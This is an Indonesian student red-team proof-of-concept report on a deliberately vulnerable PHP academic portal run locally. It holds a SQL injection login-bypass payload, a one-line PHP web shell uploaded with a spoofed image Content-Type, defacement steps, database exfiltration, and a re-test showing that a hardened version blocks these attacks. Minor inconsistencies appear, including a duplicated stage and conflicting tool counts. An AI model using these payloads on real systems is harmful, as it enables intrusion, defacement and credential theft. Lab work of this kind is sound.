# Proof of Concept (PoC) Report — Red Team 2

## 1. Nama Kerentanan
- **SQL Injection Authentication Bypass** (CWE-89) pada `POST /login.php`
- **Unrestricted File Upload** (CWE-434) pada `POST /upload.php`
- **Path Traversal** (CWE-22) pada penyimpanan file upload

## 2. Target
`v1-vulnerable` — Portal Informasi Akademik (PHP + SQLite) — Tim 2

## 3. Tingkat Risiko
**Critical** — Memungkinkan bypass autentikasi, upload & eksekusi web shell, dan penimpaan halaman utama (defacement).

## 4. Ringkasan Temuan

| Endpoint | Celah | Dampak |
|----------|-------|--------|
| `POST /login.php` | String interpolation di query SQL (`"SELECT ... WHERE username = '$username'"`) | Login bypass tanpa password valid |
| `POST /upload.php` | Hanya validasi `Content-Type` header (client-spoofable) | Upload file PHP berbahaya |
| `POST /upload.php` | Tidak pakai `basename()`, file disimpan dengan nama asli | Path traversal (`../index.php`) |
| Folder `uploads/` | File PHP bisa dieksekusi langsung | Remote Command Execution via web shell |

## 5. Langkah Reproduksi (Manual Step-by-Step + Tools Arsa)

### Tool Arsenal (Arsa — PoC Developer)
Arsa membangun 3 tool modular, masing-masing untuk 1 tahap serangan:
| Tool | Fungsi | Pengguna |
|------|--------|----------|
| `sqli_login.py` | SQLi bypass → session cookie | Kelvin |
| `upload_webshell.py` | Upload webshell + Content-Type spoof | Kelvin |
| `deface.py` | Web shell → overwrite index.php | Ali |

### Tahap 1 — SQLi Login Bypass (Kelvin pakai tool Arsa)
```bash
python3 sqli_login.py http://127.0.0.1:8000
# Output: cookie.txt (PHPSESSID)
```

### Tahap 1 — SQLi Login Bypass (Kelvin pakai tool Arsa)
```bash
python3 sqli_login.py http://127.0.0.1:8000
# Output: cookie.txt (PHPSESSID)
```
Atau manual via Burp Suite:
```http
POST /login.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin' --&password=x
```
**Hasil:** Session staf didapat → cookie.txt

### Tahap 2 — Upload Web Shell (Kelvin pakai tool Arsa)
```bash
python3 upload_webshell.py http://127.0.0.1:8000
# Output: webshell_url.txt
```
Atau manual via Burp Suite (Content-Type spoofing):
```http
POST /upload.php HTTP/1.1
Cookie: PHPSESSID=...

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="webshell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
------WebKitFormBoundary--
```
**Hasil:** `webshell.php` live di `/uploads/webshell.php`

### Tahap 3 — DEFACE (Ali take over!) 🔥

**CARA MANUAL (lebih keren — Ali sebagai Defacing Specialist):**
1. Buka browser → akses URL di `webshell_url.txt`
2. Web Shell file manager muncul
3. Navigasi ke folder root → klik `index.php`
4. Buka `deface_page.html` → copy semua
5. Paste ke editor webshell → **Save & Overwrite**
6. Refresh homepage → **BOOM! DEFACED!** 💀

**Atau via terminal (pakai tool Arsa):**
```bash
python3 deface.py http://127.0.0.1:8000
```

### Tahap 4 — Verifikasi
Buka `GET /` — halaman utama menampilkan deface page Red Team 2 dengan Matrix rain, glitch text, dan skull ASCII animation.

## 6. Dampak
1. Penyerang dapat **melewati login** tanpa kredensial valid
2. Penyerang dapat **mengunggah web shell** (PHP backdoor)
3. Web shell memberikan **Remote Command Execution** penuh di server
4. Penyerang dapat **menimpa halaman utama** (defacement)
5. Semua konten portal dapat **dihapus/dimodifikasi**

## 7. Hasil Re-Test (`v2-hardened` - Flask)

| Pengujian | v1-vulnerable (PHP) | v2-hardened (PHP) |
|-----------|---------------------|---------------------|
| SQLi Login Bypass | ✅ Berhasil (HTTP 302) | ❌ Ditolak (HTTP 401) — `SQLI_ATTEMPT` |
| Upload Web Shell (.php spoofed as image/jpeg) | ✅ Berhasil (HTTP 200) | ❌ Ditolak (HTTP 403) — `BLOCKED_UPLOAD` |
| Upload PNG valid | ✅ Berhasil | ✅ Berhasil (UUID rename) |
| Defacement | ✅ Berhasil | ❌ Ditolak |
| Logging & Alert | ❌ Tidak ada | ✅ Tercatat di `/soc` & Discord Webhook |

## 8. Dampak Tambahan: Data Exfiltration (Lutfi)

Setelah deface, Lutfi melakukan **post-exploitation data exfiltration**:

```bash
python3 db_exfil.py http://127.0.0.1:8000
```

**Hasil:**
- `portal.db` berhasil dicuri (`stolen_portal.db`)
- Semua username & password terekstrak (tersimpan PLAINTEXT!)
- Laporan disimpan di `stolen_credentials.txt`

**Bukti impact ganda:**
| Jenis Serangan | Pelaku | Dampak |
|---------------|--------|--------|
| Defacement | Ali | Halaman utama berubah total |
| Data Breach | Lutfi | Database + kredensial dicuri |
| Credential Theft | Lutfi | Admin password terbongkar |

## 9. Anggota Red Team 2 — Semua Aktif Menyerang!
| Nama | Peran | Aksi Serangan |
|------|-------|---------------|
| **Adit** | Reconnaissance | Memetakan target, inspeksi form, identifikasi celah |
| **Kelvin** | Exploit & Bypass | SQLi Login Bypass → dapatkan session admin |
| **Arsa** | PoC Developer & Toolsmith | Bangun 4 tools + jalankan upload webshell |
| **Ali** | Team Lead & Defacing | Buka webshell → edit index.php → paste deface → BOOM! |
| **Lutfi** | Post-Exploitation & Docs | Curi database → bongkar kredensial + susun laporan |
| **Andi** | Re-Test & Verification | Uji semua serangan ke v2 → buktikan ditolak |
